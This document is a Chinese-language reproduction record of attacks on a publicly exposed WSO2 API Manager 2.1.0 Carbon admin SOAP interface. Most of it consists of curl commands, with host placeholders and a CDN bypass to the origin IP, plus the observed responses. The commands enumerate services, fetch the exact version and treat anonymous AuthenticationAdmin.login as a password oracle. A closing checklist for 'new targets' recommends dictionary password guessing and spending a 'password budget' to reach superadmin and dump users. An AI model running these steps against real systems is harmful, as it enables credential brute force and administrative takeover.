# WSO2 APIM / Carbon Axis2 内部管理服务公网暴露 —— 复现记录

## 结论
WSO2 API Manager 的 Carbon 内部 management service（Axis2 SOAP，默认挂在 `/services/`）被暴露在公网源站上，
未按官方部署规范做网络隔离。三种可利用面：

1. 匿名枚举服务面 + 拿精确版本（EOL 判定）
2. `AuthenticationAdmin.login` 可被匿名执行 → 无验证码/无限流的**口令校验 oracle**
3. `UserAdmin` / `RemoteUserStoreManagerService` / `IdentityApplicationManagementService`
   的 SOAP 端点在公网可 POST，业务层鉴权是唯一闸门

## 实测环境
- 目标：`https://<HOST>`（源站 `<ORIGIN_IP>:443`，自有 AS 段，公网可直连；前置 CDN 需绕过）
- 产品回显：`WSO2 API Manager-2.1.0`（2016 年 EOL）
- 客户端：`curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>`，请求间隔 ≥5s

---

## 1) 服务面匿名可列

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -D- -o body.txt "https://<HOST>/services/"
```

实测响应：`HTTP/1.1 200`，514B，`<title>Axis2: Services</title>`，
列出 `echo` / `WorkflowCallbackService` / `Version`。

## 2) 匿名取精确版本

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -X POST "https://<HOST>/services/Version" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:getVersion"' \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><getVersion xmlns="http://version.services.core.carbon.wso2.org"/></soap:Body></soap:Envelope>'
```

实测响应：`HTTP/1.1 200` / 302B / `application/soap+xml`

```xml
<ns:getVersionResponse xmlns:ns="http://version.services.core.carbon.wso2.org">
  <ns:return>WSO2 API Manager-2.1.0</ns:return>
</ns:getVersionResponse>
```

## 3) AuthenticationAdmin 匿名执行 login（口令校验 oracle）

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -X POST "https://<HOST>/services/AuthenticationAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:login"' \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><ns:login xmlns:ns="http://authentication.services.core.carbon.wso2.org"><ns:username>admin</ns:username><ns:password>admin</ns:password></ns:login></soap:Body></soap:Envelope>'
```

实测响应（失败）：

```
HTTP/1.1 500
Content-Type: application/soap+xml; charset=UTF-8; action="urn:loginAuthenticationAdminAuthenticationException"
（370B，soap:Fault，faultcode soap:Receiver）
```

**关键判据**：把 `username` 换成确定不存在的用户（`probe_nonexistent_9f3x`），
响应与上面**逐字节相同**（md5 `bca0e15474c54c72d391767f2857178c`）。

含义：
- 不存在用户枚举面（没有 oracle 让你确认账号存在性）；
- 但也正因此它是一个**干净的口令 oracle**：同一组凭据对/不对，答得清楚；
- 该端点无验证码、无速率限制、不走 `/carbon/` 的登录页防护，唯一屏障是口令强度。

成功时形态：`HTTP/1.1 200` + `loginResponse` 返回 `true`，并下发 Carbon 会话（JSESSIONID），
之后可带该会话调用管理方法。

## 4) 匿名调用直接拿到业务返回值

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -X POST "https://<HOST>/services/AuthenticationAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:getAuthenticatorName"' \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><getAuthenticatorName xmlns="http://authentication.services.core.carbon.wso2.org"/></soap:Body></soap:Envelope>'
```

实测响应：`HTTP/1.1 200`

```xml
<ns:getAuthenticatorNameResponse xmlns:ns="http://authentication.services.core.carbon.wso2.org">
  <ns:return>DefaultCarbonAuthenticator</ns:return>
</ns:getAuthenticatorNameResponse>
```

`action="urn:isDisabled"` → `<ns:return>false</ns:return>`。

零凭据拿到真实实现返回值 = 内部管理面被当公网 API 使用。

## 5) 内部 admin service 已部署且 SOAP 端点公网可达

```bash
# 对照 A：不带任何 Authorization
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> -o /dev/null -D- \
  -X POST "https://<HOST>/services/UserAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsers"'
# → HTTP/1.1 401 + WWW-Authenticate: Basic realm="WSO2 API Manager"

# 对照 B：带 Bearer（0-role 或 191-role 含 admin 的 JWT 都一样）
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -X POST "https://<HOST>/services/UserAdmin" \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:listUsers"' \
  -H "Authorization: Bearer <TOKEN>" \
  --data '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><listUsers xmlns="http://org.apache.axis2/xsd"/></soap:Body></soap:Envelope>'
# → HTTP/1.1 500, 448B, <faultcode>soap:Server</faultcode>
#   <faultstring>Authentication failure</faultstring>  (Carbon 错误码 50977 "Authentication failure")

# 对照 C：把 action 改成不存在的操作
#   action="urn:bogusOpXYZ" → 500「EPR for the Operation not found」
#   /services/NoSuchSvcXYZ  → 404
```

判读：
- 401 + `Basic realm="WSO2 API Manager"` 是**传输层/入口**的门；
- `code 50977 Authentication failure` 是 **Carbon 业务层**的拒绝 —— 请求已经穿透到 admin service
  内部方法分派，说明服务完整部署且公网可达，只剩下"业务口令/会话"这一关；
- 不存在的 action 回 `EPR for the Operation not found`，不存在的服务回 404，
  正好证明 50977 不是统一拦截页造的假象。

**重要**：从 WSO2 自身 OAuth2 端点匿名签发的 token（0-role，或 JWT role 声明里含 `admin`/`Internal`
的 191-role 长 token）在这里都不被采纳 —— OAuth 侧角色与 Carbon 管理面是两套体系。
不要把「token 里有 admin」误记为已取得越权。

同类 service 同法验证：`RemoteUserStoreManagerService`、`IdentityApplicationManagementService`
（action 分别用各自的 `urn:<op>`，命名空间按 WSDL 惯例）。

## 6) 反证：403 不等于被封

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> -D- "https://<HOST>/services/UserAdmin?wsdl"
# → HTTP/1.1 403
#   Access to service metadata for service: UserAdmin has been forbidden
```

这是 WSO2 自身配置（`<HideAdminServiceWSDLs>true</HideAdminServiceWSDLs>`，
对应 `HasAdminServiceWSDLFilter` / `HideAdminServiceWSDLFilter`），**只挡元数据，不挡 invoke**。

```bash
curl ... "https://<HOST>/carbon/"            # → 403 / 93B "Request forbidden by administrative rules"
curl ... "https://<HOST>/services/../carbon/" # → 404（Axis2 不做路径归一化穿越，别浪费轮次）
```

## 判据汇总（打新目标时按顺序看）

| 观察 | 结论 |
|---|---|
| `/services/` 200 + `<title>Axis2: Services</title>` | 服务面公网可列，继续 |
| `/services/Version` 匿名回 `<return>WSO2 API Manager-x.y.z</return>` | 拿到精确版本，查该版本已知 CVE / EOL |
| `AuthenticationAdmin` login 500/370B 且换不存在用户逐字节相同 | 无用户枚举，但存在口令 oracle；可按字典评估口令强度（保持 ≥5s 间隔） |
| `AuthenticationAdmin` getAuthenticatorName 匿名回 `DefaultCarbonAuthenticator` | 业务逻辑确实可匿名执行 |
| `UserAdmin` 带任意 Bearer → 50977；不带 → 401 Basic realm | admin service 已部署且可达，闸门只在业务口令 |
| `UserAdmin?wsdl` 403 "metadata ... forbidden" | WSO2 自身 WSDL 隐藏，不是边界拦截 |
| `/services/` 404/403 且各种 --resolve 都一样 | 服务面未暴露（正确部署），本条不成立 |

## 常见失败原因
1. **打到了 CDN/边缘**：`/services/` 回统一 403/404 或通用 HTML。必须 `--resolve <HOST>:443:<ORIGIN_IP>`
   或 `--connect-to <HOST>:443:<HOST>:443:<ORIGIN_IP>`，并保持真实 SNI。
2. **本机挂代理 / fake-ip**：会看到代理的 200 页。一律 `curl --noproxy '*'`
   （Python 用 `requests(...).trust_env = False`）。
3. **SOAP 版本写法错**：Carbon 走 SOAP 1.2，`action` 放在 `Content-Type: application/soap+xml; ...; action="urn:xxx"`
   里。用 SOAP 1.1 的 `SOAPAction:` 头常回 400/500。
4. **命名空间写错**：`login` → `http://authentication.services.core.carbon.wso2.org`；
   `getVersion` → `http://version.services.core.carbon.wso2.org`；`UserAdmin.listUsers` → `http://org.apache.axis2/xsd`。
   写错表现为 `EPR for the Operation not found`。
5. **目标确实做了隔离**：只有 `Version`，`AuthenticationAdmin` 404 → 不成立，
   不要把 401 + Basic realm 当漏洞写。

## 影响与定性
- 暴露的是"管理面入口 + 无防护的凭据校验"，不是直接数据越权（本次未取得任何业务数据）。
- 价值点：`AuthenticationAdmin` 一旦命中口令，即为 Carbon 超管 —— 可管理 API/应用/订阅秘钥、
  枚举与修改用户角色；`UserAdmin.listUsers` 成功后可直接 dump 用户库。
- 对 WSO2 站点，先花 30 秒跑第 1)/2) 两步定性，再决定是否投入口令预算，避免在已正确隔离的站点上空转。